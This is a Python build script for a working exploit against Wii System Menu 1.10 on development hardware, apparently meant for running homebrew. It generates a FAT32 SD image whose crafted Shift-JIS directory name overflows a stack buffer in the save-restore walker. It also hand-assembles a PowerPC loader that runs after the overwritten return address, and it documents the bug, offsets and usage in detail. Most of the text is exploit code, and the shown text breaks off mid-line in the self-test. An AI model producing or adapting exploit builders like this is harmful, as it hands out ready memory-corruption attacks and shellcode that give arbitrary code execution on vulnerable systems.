#!/usr/bin/env python3
"""
writin_dirdy_110_build.py  --  portable, from-scratch SD-image builder for the
System Menu 1.10 "starlight" (SESWIIFC000056) SD-restore ("writin' dIRDy")
exploit on NDEV/RVT hardware.

  * No base image required -- generates the whole FAT32 card image itself.
  * No binaries embedded: the FAT32 volume, the weaponized save tree, the
    stage-1 PPC loader, the MBR and (in two-stage mode) the savezelda wrapper
    are all computed here from the BOOTIRD_110 profile.
  * --save-id picks the 4-char title/save ID the menu offers to restore.
  * --elf drops in your homebrew (ELF or DOL).

Two payload modes, chosen by whether --loader is given:
  direct  (no --loader) : payload (<= 512 KiB staging cap) -> A:/BOOT.DOL, run in place
  staged  (--loader)    : savezelda loader.bin -> A:/BOOT.DOL ; your ELF -> BOOT.ELF
                          (savezelda streams it uncapped -- use for HackMii etc.)

Usage:
    python3 writin_dirdy_110_build.py --elf game.dol -o card.img
    python3 writin_dirdy_110_build.py --elf boot.elf --loader loader.bin -o card.img
    python3 writin_dirdy_110_build.py --self-test --proof proof.raw --bootelf hackmii.raw

Then flash the WHOLE image to an SD card (dd / Win32DiskImager), pick a save/title
the menu can restore, and run the SD-restore. The smashed return lands in the
stage-1 loader planted in the DMA'd root block.

----------------------------------------------------------------------------
HOW THE EXPLOIT WORKS  (System Menu 1.10 starlight / SESWIIFC000056)

1. THE BUG.  The menu's "restore save from SD" walker copies each directory-name
   component into a fixed stack buffer with no bound check. A crafted deep tree
   whose level-1 directory carries a 132-byte name overruns the frame and
   overwrites the saved return address (byte offset 92 of the name). Descent is
   triggered by a name that starts with '/' and has a second '/' within the
   first 128 bytes, so the name is '/' + fill + '/' + fill with the return
   address spliced in.

2. THE RETURN TARGET.  0x814B5E60 = the DMA'd root-directory block (0x814B5E20)
   + 0x40.  The return bytes must survive the LFN<->Shift-JIS round trip the
   menu performs (81 4B is a valid CP932 lead+trail pair), enforced at build.

3. WHY DMA / HARDWARE ONLY.  Broadway's instruction fetcher doesn't snoop the
   data cache, so a CPU-written stub is never fetched. The stub must arrive by
   DMA -- it rides inside the root-directory sector the SD driver DMAs into
   0x814B5E20, so returning to +0x40 runs it. Dolphin models neither the SJIS
   quirk nor the icache wall: real hardware only.

4. STAGE-1.  Opens A:/boot.dol, streams it to the staging buffer (0x81740000,
   cap 0x817C0000 = 512 KiB) and runs it. For payloads over the cap, --loader
   wraps savezelda's loader.bin as A:/boot.dol; savezelda then streams BOOT.ELF
   from the SD root uncapped.

Build-specific: every address is System Menu 1.10 starlight (SESWIIFC000056).
Does nothing on retail Wii or any other menu revision. Flashing erases the card.
----------------------------------------------------------------------------
"""

import argparse, struct, sys, hashlib
from dataclasses import dataclass

SECTOR = 512
EOC = 0x0FFFFFFF

# CP932 / Shift-JIS byte classes used to encode the overflow name.
SJIS_SINGLES = set(range(0x20, 0x7F))                       # printable ASCII
SJIS_LEADS = set(range(0x81, 0xA0)) | set(range(0xE0, 0xFD))

# ======================================================================
#  TargetProfile -- every menu-version-specific value lives here.
#  Porting to a new menu = fill a new profile; the logic has no magic numbers.
# ======================================================================
@dataclass
class TargetProfile:
    name: str
    # --- menu code entry points (re-derived per version via disasm matching) ---
    fa_open: int
    fa_read: int
    printf: int
    # --- DMA memory map (hardware) ---
    rootb: int            # MEM1 buffer the SD driver DMAs the root sector into
    stage1_off: int       # stub offset inside that block (also the return target)
    staging_base: int     # FARead staging buffer
    staging_cap: int      # loader's cap register -> size limit
    page: int             # lis high-half for la-style addressing (rootb >> 16)
    read_chunk: int       # FARead chunk size
    # --- stage-1 string table (offsets inside the root block) ---
    str_path_off: int
    str_mode_off: int
    str_fail_off: int
    str_jump_off: int
    str_path: bytes
    str_mode: bytes
    str_fail: bytes
    str_jump: bytes
    # --- overflow tree geometry (BYTE space; the stack copy is byte-wise) ---
    tree_depth: int
    l1_name_bytes: int        # 132: length of the depth-1 overflow name
    l1_lr_byte_off: int       # 92: byte offset of the saved LR in the name
    l1_slash_bytes: tuple     # (0, 124): byte offsets of the descend-trigger '/'
    deep_name_bytes: int      # 250: length of depth 2..N names (pure fill)
    fill_letters: bytes       # one fill letter per level ("ABCDEFGHIJ")
    short_alias_fmt: str      # short-name alias per level, e.g. "L%02d"
    dummies: tuple            # empty sibling dirs at each level
    # --- savezelda two-stage ---
    savezelda_entry: int      # 0x90000020: loader.bin load addr + entry
    bootelf_dirent_off: int   # 0x1A0: where BOOT.ELF's dirent sits in the block
    # --- FAT volume (reproduce the proven BPB; mostly CONST/CHOICE) ---
    bpb_jmp: bytes
    bpb_oem: bytes
    media: int
    sec_per_track: int
    num_heads: int
    drive_num: int
    vol_id: int
    vol_label: bytes
    rsvd: int
    nfats: int
    sec_per_clus: int
    fsinfo_sec: int
    bkboot_sec: int
    part_start: int
    mbr_part_type: int
    default_volume_sectors: int
    fat_size_sectors: int = 0   # 0 => compute from volume size

    @property
    def stage1_entry(self):
        return self.rootb + self.stage1_off

    @property
    def size_limit(self):
        return self.staging_cap - self.staging_base


# ---- boot-IRD 1.10 "starlight" (SESWIIFC000056) --------------------------
# Addresses recovered by cross-binary masked matching against 1.22A and
# confirmed byte-for-byte against writin_dirdy_ses56_proof.raw (see --self-test).
BOOTIRD_110 = TargetProfile(
    name="bootird_110_starlight",
    fa_open=0x81364E60, fa_read=0x81364E8C, printf=0x8133F08C,
    rootb=0x814B5E20, stage1_off=0x40,
    staging_base=0x81740000, staging_cap=0x817C0000, page=0x814B,
    read_chunk=0x4000,
    str_path_off=0x168, str_mode_off=0x178, str_fail_off=0x17C, str_jump_off=0x188,
    str_path=b"A:/boot.dol\x00", str_mode=b"r\x00",
    str_fail=b"LOADFAIL\r\n\x00", str_jump=b"JUMP %x %x\r\n\x00",
    tree_depth=10,
    l1_name_bytes=132, l1_lr_byte_off=92, l1_slash_bytes=(0, 124),
    deep_name_bytes=250,
    fill_letters=b"ABCDEFGHIJ", short_alias_fmt="L%02d",
    dummies=("D1", "D2"),
    savezelda_entry=0x90000020, bootelf_dirent_off=0x1A0,
    bpb_jmp=bytes.fromhex("eb5a90"), bpb_oem=b"MSWIN4.1",
    media=0xF8, sec_per_track=9, num_heads=2, drive_num=0x80,
    vol_id=0x1A053106, vol_label=b"DOLPHINSD\x00\x00",
    rsvd=32, nfats=2, sec_per_clus=1, fsinfo_sec=1, bkboot_sec=6,
    part_start=2048, mbr_part_type=0x0C, default_volume_sectors=69632,
    fat_size_sectors=0,
)

# ======================================================================
#  Mini PPC assembler + stage-1 loader (re-emitted from the profile)
#  Reproduces the proof's loader at rootb+0x40 exactly.
# ======================================================================
def build_loader(p: TargetProfile) -> bytes:
    def W(x): return struct.pack(">I", x & 0xFFFFFFFF)
    def lis(rD, imm): return W(0x3C000000 | rD << 21 | (imm & 0xFFFF))
    def addi(rD, rA, s): return W(0x38000000 | rD << 21 | rA << 16 | (s & 0xFFFF))
    def li(rD, s): return addi(rD, 0, s)
    def mr(rD, rS): return W(0x7C000378 | rS << 21 | rD << 16 | rS << 11)
    def bl(pc, t): return W(0x48000001 | ((t - pc) & 0x3FFFFFF))
    def b(pc, t): return W(0x48000000 | ((t - pc) & 0x3FFFFFF))
    def bself(): return W(0x48000000)
    def cmpwi(rA, s): return W(0x2C000000 | rA << 16 | (s & 0xFFFF))
    def cmplw(rA, rB): return W(0x7C000040 | rA << 16 | rB << 11)
    def cmpw(rA, rB): return W(0x7C000000 | rA << 16 | rB << 11)
    def beq(pc, t): return W(0x41820000 | ((t - pc) & 0xFFFC))
    def bne(pc, t): return W(0x40820000 | ((t - pc) & 0xFFFC))
    def bge(pc, t): return W(0x40800000 | ((t - pc) & 0xFFFC))
    def lwz(rD, d, rA): return W(0x80000000 | rD << 21 | rA << 16 | (d & 0xFFFF))
    def lbzx(rD, rA, rB): return W(0x7C0000AE | rD << 21 | rA << 16 | rB << 11)
    def stbx(rS, rA, rB): return W(0x7C0001AE | rS << 21 | rA << 16 | rB << 11)
    def add(rD, rA, rB): return W(0x7C000214 | rD << 21 | rA << 16 | rB << 11)
    def subf(rD, rA, rB): return W(0x7C000050 | rD << 21 | rA << 16 | rB << 11)
    def slwi(rD, rA, n): return W(0x54000000 | rA << 21 | rD << 16 | n << 11 | 29 << 1)
    def dcbf(rA, rB): return W(0x7C0000AC | rA << 16 | rB << 11)
    def icbi(rA, rB): return W(0x7C0007AC | rA << 16 | rB << 11)
    def mtlr(rS): return W(0x7C0803A6 | rS << 21)

    ROOTB, BASE = p.rootb, p.stage1_entry
    STAGE, CAP = p.staging_base, p.staging_cap

    def la(reg, target):
        return lis(reg, p.page) + addi(reg, reg, target - (p.page << 16))

    code = b""
    def emit(w):
        nonlocal code; code += w

    emit(la(3, ROOTB + p.str_path_off))
    emit(la(4, ROOTB + p.str_mode_off))
    emit(bl(BASE + len(code), p.fa_open))
    emit(cmpwi(3, 0)); FAIL_MARK = len(code); emit(W(0))
    emit(mr(26, 3)); emit(lis(27, STAGE >> 16)); emit(li(29, p.read_chunk)); emit(lis(28, CAP >> 16))
    LOOP = BASE + len(code)
    emit(mr(3, 27)); emit(li(4, 1)); emit(mr(5, 29)); emit(mr(6, 26))
    emit(bl(BASE + len(code), p.fa_read))
    emit(add(27, 27, 3)); emit(cmplw(3, 29)); emit(bne(BASE + len(code), 0)); BNE_MARK = len(code) - 4
    emit(cmplw(27, 28)); emit(bge(BASE + len(code), 0)); BGE_CAP = len(code) - 4
    emit(b(BASE + len(code), LOOP))
    DONE = BASE + len(code)
    emit(lis(31, STAGE >> 16)); emit(lwz(30, 0xE0, 31))
    emit(la(3, ROOTB + p.str_jump_off)); emit(mr(4, 30)); emit(subf(5, 31, 27)); emit(bl(BASE + len(code), p.printf))
    emit(li(25, 0)); SEG = BASE + len(code)
    emit(cmpwi(25, 18)); BGE_FLUSH = len(code); emit(W(0))
    emit(slwi(24, 25, 2)); emit(add(23, 31, 24)); emit(lwz(22, 0x00, 23)); emit(lwz(21, 0x48, 23)); emit(lwz(20, 0x90, 23))
    emit(cmpwi(20, 0)); BEQ_NEXT = len(code); emit(W(0))
    emit(add(22, 22, 31)); emit(li(19, 0)); COPY = BASE + len(code)
    emit(cmpw(19, 20)); BGE_SEGFL = len(code); emit(W(0))
    emit(lbzx(18, 22, 19)); emit(stbx(18, 21, 19)); emit(addi(19, 19, 1)); emit(b(BASE + len(code), COPY))
    SEGFL = BASE + len(code); emit(li(19, 0)); FL = BASE + len(code)
    emit(cmpw(19, 20)); BGE_NEXT2 = len(code); emit(W(0))
    emit(dcbf(21, 19)); emit(icbi(21, 19)); emit(addi(19, 19, 0x20)); emit(b(BASE + len(code), FL))
    NEXT = BASE + len(code); emit(addi(25, 25, 1)); emit(b(BASE + len(code), SEG))
    FLUSHJUMP = BASE + len(code)
    emit(lwz(21, 0xD8, 31)); emit(lwz(20, 0xDC, 31)); emit(li(18, 0)); emit(li(19, 0)); BSS = BASE + len(code)
    emit(cmpw(19, 20)); BGE_JUMP = len(code); emit(W(0))
    emit(stbx(18, 21, 19)); emit(addi(19, 19, 1)); emit(b(BASE + len(code), BSS))
    JUMP = BASE + len(code)
    emit(W(0x7C0004AC)); emit(W(0x4C00012C)); emit(mtlr(30)); emit(W(0x4E800020))
    FAIL = BASE + len(code)
    emit(la(3, ROOTB + p.str_fail_off)); emit(bl(BASE + len(code), p.printf)); emit(bself())

    words = [bytearray(code[i:i + 4]) for i in range(0, len(code), 4)]
    def patch(mark, target, kind):
        words[mark // 4][:] = {"beq": beq, "bne": bne, "bge": bge}[kind](BASE + mark, target)
    patch(FAIL_MARK, FAIL, "beq"); patch(BNE_MARK, DONE, "bne"); patch(BGE_CAP, DONE, "bge")
    patch(BGE_FLUSH, FLUSHJUMP, "bge"); patch(BEQ_NEXT, NEXT, "beq"); patch(BGE_SEGFL, SEGFL, "bge")
    patch(BGE_NEXT2, NEXT, "bge"); patch(BGE_JUMP, JUMP, "bge")
    return b"".join(bytes(w) for w in words)

# ======================================================================
#  ELF -> DOL (standard elf2dol); DOL passthrough; savezelda wrapper
# ======================================================================
DOL_TEXT, DOL_DATA = 7, 11
def _in_ram(a): return (0x80000000 <= a < 0x81800000) or (0x90000000 <= a < 0x94000000)
def is_elf(d): return d[:4] == b"\x7fELF"
def is_dol(d):
    if len(d) < 0x100: return False
    offs = struct.unpack_from(">18I", d, 0); addrs = struct.unpack_from(">18I", d, 0x48); sizes = struct.unpack_from(">18I", d, 0x90)
    entry = struct.unpack_from(">I", d, 0xE0)[0]; any_s = False
    for o, a, s in zip(offs, addrs, sizes):
        if s == 0: continue
        any_s = True
        if o + s > len(d) or not _in_ram(a): return False
    return any_s and _in_ram(entry)
def elf_to_dol(elf):
    if not (elf[:4] == b"\x7fELF" and elf[4] == 1 and elf[5] == 2):
        sys.exit("error: not an ELF32 big-endian PPC file")
    e_entry = struct.unpack_from(">I", elf, 24)[0]; e_phoff = struct.unpack_from(">I", elf, 28)[0]
    e_phentsize = struct.unpack_from(">H", elf, 42)[0]; e_phnum = struct.unpack_from(">H", elf, 44)[0]
    text, data = [], []; bl = bh = None
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        if struct.unpack_from(">I", elf, o)[0] != 1: continue
        po = struct.unpack_from(">I", elf, o + 4)[0]; va = struct.unpack_from(">I", elf, o + 8)[0]
        fs = struct.unpack_from(">I", elf, o + 16)[0]; ms = struct.unpack_from(">I", elf, o + 20)[0]
        fl = struct.unpack_from(">I", elf, o + 24)[0]
        if fs > 0: (text if fl & 1 else data).append([va, elf[po:po + fs]])
        if ms > fs:
            lo, hi = va + fs, va + ms
            bl = lo if bl is None else min(bl, lo); bh = hi if bh is None else max(bh, hi)
    if len(text) > DOL_TEXT or len(data) > DOL_DATA: sys.exit("error: too many ELF segments for DOL")
    if not text and not data: sys.exit("error: ELF has no loadable segments")
    hdr = bytearray(0x100); body = bytearray()
    def place(secs, off_f, addr_f, size_f):
        for i, (addr, seg) in enumerate(secs):
            body.extend(b"\x00" * ((-len(body)) % 0x20))
            struct.pack_into(">I", hdr, off_f + i * 4, 0x100 + len(body))
            struct.pack_into(">I", hdr, addr_f + i * 4, addr)
            struct.pack_into(">I", hdr, size_f + i * 4, len(seg)); body.extend(seg)
    place(text, 0x00, 0x48, 0x90); place(data, 0x1C, 0x64, 0xAC)
    if bl is not None: struct.pack_into(">I", hdr, 0xD8, bl); struct.pack_into(">I", hdr, 0xDC, bh - bl)
    struct.pack_into(">I", hdr, 0xE0, e_entry)
    return bytes(hdr) + bytes(body)

def savezelda_wrap(loader_bin: bytes, entry: int) -> bytes:
    """Wrap savezelda's loader.bin as a 1-section DOL: text @ entry, run at entry."""
    dol = bytearray(0x100)
    struct.pack_into(">I", dol, 0x00, 0x100)            # text0 file offset
    struct.pack_into(">I", dol, 0x48, entry)            # text0 load address
    struct.pack_into(">I", dol, 0x90, len(loader_bin))  # text0 size
    struct.pack_into(">I", dol, 0xE0, entry)            # entry point
    return bytes(dol) + loader_bin

def load_bytes(path):
    raw = open(path, "rb").read()
    if not raw: sys.exit(f"error: {path} is empty")
    return raw

def to_dol(raw, path):
    if is_dol(raw): return raw
    if is_elf(raw):
        print(f"  {path}: ELF ({len(raw)} B) -> converting to DOL")
        return elf_to_dol(raw)
    sys.exit(f"error: {path} is neither a valid DOL nor an ELF")

# ======================================================================
#  Shift-JIS name encoding (the overflow name lives in byte space)
# ======================================================================
def sjis_name_to_units(name: bytes):
    """A byte-space SJIS name -> UTF-16 units for the LFN. The menu decodes the
    LFN back to these exact bytes on the stack, so every byte must be an SJIS
    single or part of a valid CP932 lead+trail pair, and must round-trip."""
    units = []; i = 0
    while i < len(name):
        b = name[i]
        if b in SJIS_SINGLES:
            units.append(b); i += 1
        elif b in SJIS_LEADS and i + 1 < len(name):
            pair = bytes(name[i:i + 2])
            try:
                ch = pair.decode("cp932")
            except UnicodeDecodeError:
                raise ValueError(f"byte {i}: {pair.hex()} is not a valid CP932 pair")
            if len(ch) != 1:
                raise ValueError(f"byte {i}: {pair.hex()} does not map to a single unit")
            units.append(ord(ch)); i += 2
        else:
            raise ValueError(f"byte {i}: 0x{b:02X} is not an SJIS single or lead "
                             f"(name byte not encodable for the LFN round trip)")
    if "".join(chr(u) for u in units).encode("cp932") != name:
        raise ValueError("CP932 round-trip mismatch -- name would not survive the menu")
    return units

# ======================================================================
#  FAT32 volume builder
# ======================================================================
def lfn_checksum(name11):
    s = 0
    for ch in name11:
        s = (((s >> 1) | (s << 7)) + ch) & 0xFF
    return s

def lfn_dirents(units, short11):
    """Long name (list of UTF-16 units) -> LFN entries + (caller adds short)."""
    cks = lfn_checksum(short11)
    padded = list(units) + [0x0000]
    while len(padded) % 13 != 0:
        padded.append(0xFFFF)
    nent = len(padded) // 13
    out = bytearray()
    for seq in range(nent, 0, -1):            # physical order: last chunk first
        chunk = padded[(seq - 1) * 13: seq * 13]
        e = bytearray(32)
        e[0] = seq | (0x40 if seq == nent else 0)
        e[11] = 0x0F; e[13] = cks
        for i, u in enumerate(chunk):
            pos = (1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30)[i]
            struct.pack_into("<H", e, pos, u)
        out += e
    return bytes(out)

def short_entry(name11, attr, cl, size=0):
    e = bytearray(32)
    e[0:11] = name11; e[11] = attr
    struct.pack_into("<H", e, 20, (cl >> 16) & 0xFFFF)
    struct.pack_into("<H", e, 26, cl & 0xFFFF)
    struct.pack_into("<I", e, 28, size)
    return bytes(e)

class Volume:
    def __init__(self, p: TargetProfile, totsec=None):
        self.p = p
        self.totsec = totsec or p.default_volume_sectors
        self.fatsz = self._calc_fatsz()
        self.data_sec = p.rsvd + p.nfats * self.fatsz
        self.ncl = self.totsec - self.data_sec
        if self.ncl < 65525:
            sys.exit(f"error: {self.totsec * SECTOR // (1<<20)} MiB volume -> "
                     f"{self.ncl} clusters, below the FAT32 floor (65525). "
                     f"Use a larger --volume-mib.")
        self.v = bytearray(self.totsec * SECTOR)
        self.next_free = 3                    # cluster 2 = root (reserved below)
        self._write_bpb()
        self._init_fat()

    def _calc_fatsz(self):
        p = self.p
        if self.totsec == p.default_volume_sectors and p.fat_size_sectors:
            return p.fat_size_sectors
        for fatsz in range(1, 1 << 24):
            data = self.totsec - (p.rsvd + p.nfats * fatsz)
            need = ((data + 2) * 4 + SECTOR - 1) // SECTOR
            if fatsz >= need: return fatsz
        raise RuntimeError("fatsz")

    def _write_bpb(self):
        p = self.p; b = self.v
        b[0:3] = p.bpb_jmp; b[3:11] = p.bpb_oem
        struct.pack_into("<H", b, 11, SECTOR); b[13] = p.sec_per_clus
        struct.pack_into("<H", b, 14, p.rsvd); b[16] = p.nfats
        b[21] = p.media
        struct.pack_into("<H", b, 24, p.sec_per_track); struct.pack_into("<H", b, 26, p.num_heads)
        struct.pack_into("<I", b, 28, p.part_start)       # hidden sectors
        struct.pack_into("<I", b, 32, self.totsec)
        struct.pack_into("<I", b, 36, self.fatsz)
        struct.pack_into("<I", b, 44, 2)                  # root cluster
        struct.pack_into("<H", b, 48, p.fsinfo_sec); struct.pack_into("<H", b, 50, p.bkboot_sec)
        b[64] = p.drive_num; b[66] = 0x29
        struct.pack_into("<I", b, 67, p.vol_id)
        b[71:82] = p.vol_label; b[82:90] = b"FAT32   "
        b[510:512] = b"\x55\xaa"
        f = p.fsinfo_sec * SECTOR
        struct.pack_into("<I", b, f + 0, 0x41615252); struct.pack_into("<I", b, f + 484, 0x61417272)
        struct.pack_into("<I", b, f + 488, self.ncl - 1); struct.pack_into("<I", b, f + 492, 3)
        b[f + 510:f + 512] = b"\x55\xaa"
        b[p.bkboot_sec * SECTOR:(p.bkboot_sec + 1) * SECTOR] = b[0:SECTOR]

    def _init_fat(self):
        for f in range(self.p.nfats):
            off = (self.p.rsvd + f * self.fatsz) * SECTOR
            struct.pack_into("<I", self.v, off + 0, 0x0FFFFFF8)
            struct.pack_into("<I", self.v, off + 4, 0xFFFFFFFF)
            struct.pack_into("<I", self.v, off + 8, EOC)     # root cluster 2 = EOC
    def fat_set(self, n, val):
        for f in range(self.p.nfats):
            struct.pack_into("<I", self.v, (self.p.rsvd + f * self.fatsz) * SECTOR + n * 4, val & 0xFFFFFFFF)
    def fat_get(self, n):
        return struct.unpack_from("<I", self.v, self.p.rsvd * SECTOR + n * 4)[0] & EOC
    def clus_off(self, n): return (self.data_sec + n - 2) * SECTOR
    def alloc(self):
        n = self.next_free; self.next_free += 1
        self.fat_set(n, EOC); return n
    def write_dir(self, first_cl, dirents):
        need = max(1, (len(dirents) + SECTOR - 1) // SECTOR)
        chain = [first_cl]
        for _ in range(need - 1): chain.append(self.alloc())
        for a, b in zip(chain, chain[1:]): self.fat_set(a, b)
        self.fat_set(chain[-1], EOC)
        padded = dirents.ljust(len(chain) * SECTOR, b"\x00")
        for i, c in enumerate(chain):
            self.v[self.clus_off(c):self.clus_off(c) + SECTOR] = padded[i * SECTOR:(i + 1) * SECTOR]
    def write_file(self, data):
        n = (len(data) + SECTOR - 1) // SECTOR
        chain = [self.alloc() for _ in range(max(1, n))]
        for a, b in zip(chain, chain[1:]): self.fat_set(a, b)
        self.fat_set(chain[-1], EOC)
        for i, c in enumerate(chain):
            self.v[self.clus_off(c):self.clus_off(c) + SECTOR] = data[i * SECTOR:(i + 1) * SECTOR].ljust(SECTOR, b"\x00")
        return chain[0]

# ======================================================================
#  Weaponized tree + root block
# ======================================================================
def make_l1_name(p: TargetProfile):
    """Depth-1 overflow name, built in BYTE space then decoded to LFN units.
    Fill, two descend-trigger '/', and the saved-LR bytes at l1_lr_byte_off."""
    name = bytearray(bytes([p.fill_letters[0]]) * p.l1_name_bytes)
    for off in p.l1_slash_bytes:
        name[off] = 0x2F
    struct.pack_into(">I", name, p.l1_lr_byte_off, p.stage1_entry)
    return sjis_name_to_units(name)

def make_deep_name(p: TargetProfile, level):
    return [p.fill_letters[level - 1]] * p.deep_name_bytes

def build_tree(vol: Volume, parent_cl, level):
    p = vol.p
    self_cl = vol.alloc()
    ents = bytearray()
    ents += short_entry(b".          ", 0x10, self_cl)
    ents += short_entry(b"..         ", 0x10, parent_cl)
    for d in p.dummies:
        dc = vol.alloc()
        vol.write_dir(dc, short_entry(b".          ", 0x10, dc) + short_entry(b"..         ", 0x10, self_cl))
        ents += short_entry(d.encode().ljust(11), 0x10, dc)
    if level <= p.tree_depth:
        units = make_l1_name(p) if level == 1 else make_deep_name(p, level)
        child_cl = build_tree(vol, self_cl, level + 1) if level < p.tree_depth else _leaf(vol, self_cl, level + 1)
        short = (p.short_alias_fmt % level).encode().ljust(11)
        ents += lfn_dirents(units, short) + short_entry(short, 0x10, child_cl)
    vol.write_dir(self_cl, bytes(ents))
    return self_cl

def _leaf(vol, parent_cl, level):
    p = vol.p; self_cl = vol.alloc()
    ents = short_entry(b".          ", 0x10, self_cl) + short_entry(b"..         ", 0x10, parent_cl)
    for d in p.dummies:
        dc = vol.alloc()
        vol.write_dir(dc, short_entry(b".          ", 0x10, dc) + short_entry(b"..         ", 0x10, self_cl))
        ents += short_entry(d.encode().ljust(11), 0x10, dc)
    vol.write_dir(self_cl, ents)
    return self_cl

def generate(p: TargetProfile, title_id: bytes, boot_dol: bytes, boot_elf=None, totsec=None):
    """Build the full SD image.
      boot_dol : the DOL stage-1 opens as A:/boot.dol (payload, or savezelda wrap).
      boot_elf : optional ELF streamed by savezelda; placed in the root as BOOT.ELF.
    """
    if len(boot_dol) > p.size_limit:
        sys.exit(f"error: A:/boot.dol is {len(boot_dol)} B > staging cap "
                 f"{p.size_limit} B ({p.size_limit//1024} KiB). "
                 f"Use --savezelda to stream a large payload as BOOT.ELF instead.")
    vol = Volume(p, totsec)
    title_cl = build_tree(vol, 2, 1)            # the weaponized RABA tree
    bd_cl = vol.write_file(boot_dol)
    be_cl = be_sz = None
    if boot_elf is not None:
        be_cl = vol.write_file(boot_elf); be_sz = len(boot_elf)

    # Root block (cluster 2): real dirents coexist with the stage-1 loader, which
    # is overlaid at +stage1_off and returned into after the smash. BOOT.ELF's
    # dirent (savezelda mode) sits past the loader+strings at bootelf_dirent_off.
    root = bytearray()
    root += short_entry(title_id.ljust(11), 0x10, title_cl)
    root += short_entry(b"BOOT    DOL", 0x20, bd_cl, len(boot_dol))
    rootblock = bytearray(root.ljust(SECTOR, b"\x00"))
    rootblock[p.stage1_off:p.stage1_off + 0x128] = build_loader(p).ljust(0x128, b"\x00")
    for off, s in ((p.str_path_off, p.str_path), (p.str_mode_off, p.str_mode),
                   (p.str_fail_off, p.str_fail), (p.str_jump_off, p.str_jump)):
        rootblock[off:off + len(s)] = s
    if boot_elf is not None:
        # The root-dir scan walks 32-byte slots until a 0x00 first byte. The
        # loader+string bytes must not present a 0x00 at any slot boundary before
        # BOOT.ELF, or the scan would stop early and never see it.
        for q in range(p.stage1_off, p.bootelf_dirent_off, 32):
            if rootblock[q] == 0x00:
                sys.exit(f"error: 0x00 at root-dir slot 0x{q:X} would hide BOOT.ELF")
        rootblock[p.bootelf_dirent_off:p.bootelf_dirent_off + 32] = \
            short_entry(b"BOOT    ELF", 0x20, be_cl, be_sz)
    vol.v[vol.clus_off(2):vol.clus_off(2) + SECTOR] = rootblock
    return mbr_wrap(p, vol)

def mbr_wrap(p: TargetProfile, vol: Volume):
    nsec = vol.totsec
    mbr = bytearray(SECTOR)
    e = bytearray(16)
    e[0] = 0x00; e[1:4] = b"\xfe\xff\xff"; e[4] = p.mbr_part_type; e[5:8] = b"\xfe\xff\xff"
    struct.pack_into("<I", e, 8, p.part_start); struct.pack_into("<I", e, 12, nsec)
    mbr[0x1BE:0x1CE] = e; mbr[0x1FE:0x200] = b"\x55\xaa"
    return bytes(mbr) + b"\x00" * ((p.part_start - 1) * SECTOR) + bytes(vol.v)

# ======================================================================
#  build entry points (direct vs savezelda two-stage)
# ======================================================================
def build_card(p, title_id, payload_path, savezelda_path=None, totsec=None):
    payload = load_bytes(payload_path)
    if savezelda_path:
        loader = load_bytes(savezelda_path)
        if not is_elf(payload):
            print(f"  warning: {payload_path} is not an ELF; savezelda expects an ELF to stream")
        boot_dol = savezelda_wrap(loader, p.savezelda_entry)
        print(f"  savezelda two-stage: A:/boot.dol = {len(boot_dol)} B wrapper "
              f"(cap {p.size_limit//1024} KiB); BOOT.ELF = {len(payload)} B streamed")
        return generate(p, title_id, boot_dol, boot_elf=payload, totsec=totsec)
    boot_dol = to_dol(payload, payload_path)
    print(f"  direct: A:/boot.dol = {len(boot_dol)} B (cap {p.size_limit//1024} KiB)")
    return generate(p, title_id, boot_dol, boot_elf=None, totsec=totsec)

# ======================================================================
#  self-test (optionally cross-checked against the proof images)
# ======================================================================
def _part_root(img, p):
    PART = p.part_start * SECTOR
    rsvd = struct.unpack_from("<H", img, PART + 14)[0]; nfats = img[PART + 16]
    fatsz = struct.unpack_from("<I", img, PART + 36)[0]
    data_sec = rsvd + nfats * fatsz
    return PART, PART + data_sec * SECTOR   # (partition base, root cluster-2 off)

def self_test(proof=None, bootelf=None):
    p = BOOTIRD_110; ok = True
    ldr = build_loader(p)
    print(f"[1] loader re-emit: {len(ldr)} B sha={hashlib.sha256(ldr).hexdigest()[:16]}")

    # overflow name encodes and round-trips; LR lands at the right byte
    units = make_l1_name(p)
    name = "".join(chr(u) for u in units).encode("cp932")
    lr = struct.unpack_from(">I", name, p.l1_lr_byte_off)[0]
    name_ok = (len(name) == p.l1_name_bytes and lr == p.stage1_entry
               and name[0] == 0x2F and all(name[o] == 0x2F for o in p.l1_slash_bytes))
    print(f"[2] overflow name: {len(name)} B, {len(units)} units, "
          f"LR@{p.l1_lr_byte_off}=0x{lr:08X} (want 0x{p.stage1_entry:08X}): {name_ok}")
    ok &= name_ok

    # generate a direct card with a tiny dummy DOL and re-parse the weapon
    dummy = bytearray(0x120); struct.pack_into(">I", dummy, 0x00, 0x100)
    struct.pack_into(">I", dummy, 0x48, 0x80004000); struct.pack_into(">I", dummy, 0x90, 0x20)
    struct.pack_into(">I", dummy, 0xE0, 0x80004000)
    img = generate(p, b"RABA", bytes(dummy))
    PART, rb = _part_root(img, p)
    gen_loader = img[rb + p.stage1_off: rb + p.stage1_off + len(ldr)]
    print(f"[3] generated {len(img)//(1<<20)} MiB; loader in image == re-emit: {gen_loader == ldr}")
    ok &= gen_loader == ldr

    # generate a savezelda card; BOOT.ELF dirent must be present and findable
    fake_loader = bytes(range(256)) * 20
    fake_elf = b"\x7fELF" + b"\x00" * 4000
    img2 = generate(p, b"RABA", savezelda_wrap(fake_loader, p.savezelda_entry), boot_elf=fake_elf)
    _, rb2 = _part_root(img2, p)
    be = img2[rb2 + p.bootelf_dirent_off: rb2 + p.bootelf_dirent_off + 11]
    slots_ok = all(img2[rb2 + q] != 0 for q in range(p.stage1_off, p.bootelf_dirent_off, 32))
    print(f"[4] savezelda card: BOOT.ELF dirent=={be==b'BOOT    ELF'}  "
          f"no 0x00 at slots 0x40..0x{p.bootelf_dirent_off:X}:{slots_ok}")
    ok &= be == b"BOOT    ELF" and slots_ok

    # cross-check against the known-good proof image (direct mode)
    if proof:
        g = open(proof, "rb").read(); _, grb = _part_root(g, p)
        gl = g[grb + p.stage1_off: grb + p.stage1_off + len(ldr)]
        gname_units_ok = g[grb + 0x00:grb + 11] == b"RABA       "
        print(f"[5] proof loader == re-emit: {gl == ldr}   proof RABA dirent: {gname_units_ok}")
        ok &= gl == ldr and gname_units_ok
    # cross-check the savezelda layout against the HackMii-booting proof
    if bootelf:
        g = open(bootelf, "rb").read(); _, grb = _part_root(g, p)
        gbe = g[grb + p.bootelf_dirent_off: grb + p.bootelf_dirent_off + 11]
        gdol = g[grb + 0x20: grb + 0x2B]
        print(f"[6] bootelf proof: BOOT.DOL@0x20:{gdol==b'BOOT    DOL'}  "
